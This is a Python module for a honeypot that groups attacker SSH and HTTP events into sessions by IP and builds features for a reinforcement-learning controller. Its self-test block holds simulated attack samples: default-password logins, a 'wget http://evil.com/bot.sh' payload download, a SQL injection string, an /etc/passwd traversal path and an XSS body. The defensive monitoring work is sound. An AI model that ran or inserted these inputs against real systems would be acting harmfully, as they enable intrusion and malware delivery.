"""Session management for real attacker traffic."""
import time
import threading
import numpy as np
from typing import Dict, Any, Optional, List

from attack_classifier import AttackClassifier, ATTACK_TYPES


class AttackerSession:
    """Represents one attacker session grouped by source IP."""

    def __init__(self, source_ip: str, first_event_time: float):
        self.source_ip = source_ip
        self.created_at = first_event_time
        self.last_event_time = first_event_time
        self.events: List[Dict[str, Any]] = []
        self.classified_types: List[int] = []

        # Session state
        self.state = 'pre_auth'  # pre_auth | auth_attempt | post_auth | closed
        self.step_count = 0
        self.suspicion_level = 0.0
        self.intel_count = 0
        self.engagement_seconds = 0.0

        # Artifact tracking
        self.unique_commands: set = set()
        self.unique_credentials: set = set()
        self.unique_paths: set = set()
        self.has_file_transfer = False
        self.auth_success = False

        # Action history
        self.actions_taken: List[int] = []
        self.last_action: Optional[int] = None

        # RL control flags
        self.pending_decision = False
        self.done = False

    def add_event(self, event: Dict[str, Any], attack_type_idx: int):
        """Add a new event to this session."""
        self.events.append(event)
        self.classified_types.append(attack_type_idx)
        self.last_event_time = time.time()
        self.pending_decision = True

        # Re-activate session if attacker returns after timeout
        if self.done:
            self.done = False

        # Update session state based on event
        eventid = event.get('eventid', '')
        if 'login.failed' in eventid:
            self.state = 'auth_attempt'
            cred = f"{event.get('username', '')}:{event.get('password', '')}"
            self.unique_credentials.add(cred)
        elif 'login.success' in eventid:
            self.state = 'post_auth'
            self.auth_success = True
            cred = f"{event.get('username', '')}:{event.get('password', '')}"
            self.unique_credentials.add(cred)
        elif 'command.input' in eventid:
            cmd = event.get('input', '')
            if cmd:
                self.unique_commands.add(cmd)
        elif 'file_download' in eventid or 'file_upload' in eventid:
            self.has_file_transfer = True

        # HTTP events
        path = event.get('path', '')
        if path and path != '/':
            self.unique_paths.add(path)

        # HTTP body as potential payload
        body = event.get('body', '')
        if body:
            self.unique_paths.add(f"POST:{event.get('path', '')}")

        # Update intel count
        self.intel_count = (
            len(self.unique_commands) +
            len(self.unique_credentials) +
            len(self.unique_paths) +
            (2 if self.has_file_transfer else 0)
        )

        # Update engagement
        self.engagement_seconds = self.last_event_time - self.created_at

    def get_dominant_attack_type(self) -> int:
        """Return the most significant attack type in this session."""
        if not self.classified_types:
            return 0
        priority = [8, 5, 7, 2, 3, 6, 1, 4, 0]
        type_set = set(self.classified_types)
        for atk in priority:
            if atk in type_set:
                return atk
        return self.classified_types[-1]

    def get_events_per_second(self) -> float:
        if self.engagement_seconds < 0.1:
            return 0.0
        return len(self.events) / self.engagement_seconds

    def get_timing_std(self) -> float:
        """Standard deviation of inter-arrival times."""
        if len(self.events) < 3:
            return 1.0
        times = [e.get('timestamp_epoch', 0) for e in self.events
                 if 'timestamp_epoch' in e]
        if len(times) < 3:
            return 1.0
        diffs = np.diff(sorted(times))
        return float(np.std(diffs)) if len(diffs) > 0 else 1.0

    def get_avg_payload_bytes(self) -> float:
        sizes = []
        for e in self.events:
            if 'input' in e:
                sizes.append(len(e['input']))
            elif 'body' in e and e['body']:
                sizes.append(len(e['body']))
        return sum(sizes) / max(len(sizes), 1)

    def get_event_burst_ratio(self) -> float:
        """Max events in any 1-second window / average."""
        if len(self.events) < 2:
            return 0.5
        times = sorted(e.get('timestamp_epoch', 0) for e in self.events
                       if 'timestamp_epoch' in e)
        if len(times) < 2:
            return 0.5
        # Count events per 1-second bucket
        buckets: Dict[int, int] = {}
        for t in times:
            bucket = int(t)
            buckets[bucket] = buckets.get(bucket, 0) + 1
        if not buckets:
            return 0.5
        max_bucket = max(buckets.values())
        avg_bucket = len(times) / max(len(buckets), 1)
        if avg_bucket < 0.01:
            return 0.5
        return min(max_bucket / avg_bucket, 1.0)

    def to_session_data(self) -> Dict[str, Any]:
        """Convert to dict format expected by FeatureExtractor.extract()."""
        return {
            'attack_type_idx': self.get_dominant_attack_type(),
            'event_count': len(self.events),
            'events_per_second': self.get_events_per_second(),
            'avg_payload_bytes': self.get_avg_payload_bytes(),
            'timing_std': self.get_timing_std(),
            'current_step': self.step_count,
            'engagement_seconds': self.engagement_seconds,
            'suspicion_level': self.suspicion_level,
            'intel_count': self.intel_count,
            'unique_commands': len(self.unique_commands),
            'unique_credentials': len(self.unique_credentials),
            'unique_paths': len(self.unique_paths),
            'has_file_transfer': self.has_file_transfer,
            'auth_success': self.auth_success,
            'event_burst_ratio': self.get_event_burst_ratio(),
            'time_since_last_event': time.time() - self.last_event_time,
            'source_port_entropy': 0.5,
            'payload_entropy': 0.5,
        }


class SessionManager:
    """Manages all active attacker sessions. Thread-safe."""

    def __init__(self, timeout: float = 300.0, max_duration: float = 3600.0,
                 min_events: int = 3):
        self.timeout = timeout
        self.max_duration = max_duration
        self.min_events = min_events

        self.classifier = AttackClassifier()
        self.active_sessions: Dict[str, AttackerSession] = {}
        self.completed_sessions: List[AttackerSession] = []
        self.lock = threading.Lock()

    def process_event(self, event: Dict[str, Any], source: str = 'ssh'):
        """
        Process a raw log event.

        Args:
            event: Parsed log event dict
            source: 'ssh' (Cowrie) or 'http'
        """
        ip = event.get('src_ip', event.get('remote_ip', 'unknown'))

        if source == 'ssh':
            attack_type = self.classifier.classify_ssh_event(event)
        else:
            attack_type = self.classifier.classify_http_event(event)

        with self.lock:
            if ip not in self.active_sessions:
                self.active_sessions[ip] = AttackerSession(ip, time.time())

            session = self.active_sessions[ip]
            session.add_event(event, attack_type)

    def get_pending_sessions(self) -> List[AttackerSession]:
        """Get sessions with new events needing RL decisions."""
        with self.lock:
            return [
                s for s in self.active_sessions.values()
                if s.pending_decision and not s.done
                and len(s.events) >= self.min_events
            ]

    def mark_decision_made(self, ip: str, action: int):
        """Record that an RL action was chosen for a session."""
        with self.lock:
            if ip in self.active_sessions:
                session = self.active_sessions[ip]
                session.pending_decision = False
                session.actions_taken.append(action)
                session.last_action = action
                session.step_count += 1

    def cleanup_expired(self):
        """Move expired sessions to completed list."""
        now = time.time()
        with self.lock:
            expired_ips = []
            for ip, session in self.active_sessions.items():
                if (now - session.last_event_time > self.timeout or
                        now - session.created_at > self.max_duration):
                    session.done = True
                    self.completed_sessions.append(session)
                    expired_ips.append(ip)

            for ip in expired_ips:
                del self.active_sessions[ip]

    def get_session(self, ip: str) -> Optional[AttackerSession]:
        with self.lock:
            return self.active_sessions.get(ip)

    def get_all_active_ips(self) -> List[str]:
        with self.lock:
            return list(self.active_sessions.keys())

    def get_stats(self) -> Dict[str, Any]:
        """Get summary statistics."""
        with self.lock:
            return {
                'active_sessions': len(self.active_sessions),
                'completed_sessions': len(self.completed_sessions),
                'total_events': sum(len(s.events) for s in self.active_sessions.values()),
                'active_ips': list(self.active_sessions.keys()),
            }


if __name__ == '__main__':
    mgr = SessionManager(timeout=10.0, min_events=2)

    # Simulate SSH brute force events
    events = [
        {'eventid': 'cowrie.login.failed', 'src_ip': '10.0.0.1',
         'username': 'root', 'password': 'admin', 'timestamp_epoch': time.time()},
        {'eventid': 'cowrie.login.failed', 'src_ip': '10.0.0.1',
         'username': 'root', 'password': '123456', 'timestamp_epoch': time.time() + 0.5},
        {'eventid': 'cowrie.login.success', 'src_ip': '10.0.0.1',
         'username': 'root', 'password': 'toor', 'timestamp_epoch': time.time() + 1.0},
        {'eventid': 'cowrie.command.input', 'src_ip': '10.0.0.1',
         'input': 'whoami', 'timestamp_epoch': time.time() + 2.0},
        {'eventid': 'cowrie.command.input', 'src_ip': '10.0.0.1',
         'input': 'wget http://evil.com/bot.sh', 'timestamp_epoch': time.time() + 3.0},
    ]

    # Simulate HTTP events from different IP
    http_events = [
        {'src_ip': '10.0.0.2', 'method': 'GET', 'path': '/search',
         'query_string': "q=' UNION SELECT * FROM users--", 'body': '',
         'timestamp_epoch': time.time()},
        {'src_ip': '10.0.0.2', 'method': 'GET', 'path': '/admin/../../../etc/passwd',
         'query_string': '', 'body': '', 'timestamp_epoch': time.time() + 1.0},
        {'src_ip': '10.0.0.2', 'method': 'POST', 'path': '/login',
         'query_string': '', 'body': '<script>alert(1)</script>',
         'timestamp_epoch': time.time() + 2.0},
    ]

    print("=== Processing SSH Events ===")
    for e in events:
        mgr.process_event(e, source='ssh')
        print(f"  Processed: {e.get('eventid', '')} from {e['src_ip']}")

    print("\n=== Processing HTTP Events ===")
    for e in http_events:
        mgr.process_event(e, source='http')
        print(f"  Processed: {e.get('method', '')} {e.get('path', '')} from {e['src_ip']}")

    print(f"\n=== Stats ===")
    stats = mgr.get_stats()
    print(f"  Active sessions: {stats['active_sessions']}")
    print(f"  Total events: {stats['total_events']}")
    print(f"  Active IPs: {stats['active_ips']}")

    pending = mgr.get_pending_sessions()
    print(f"\n=== Pending Sessions ({len(pending)}) ===")
    for s in pending:
        data = s.to_session_data()
        print(f"  IP: {s.source_ip}")
        print(f"    Attack: {ATTACK_TYPES[data['attack_type_idx']]}")
        print(f"    Events: {data['event_count']}")
        print(f"    Intel: {data['intel_count']}")
        print(f"    Auth success: {data['auth_success']}")
        print(f"    Unique cmds: {data['unique_commands']}")
        print(f"    Unique creds: {data['unique_credentials']}")

    print("\n[OK] Session manager test passed")
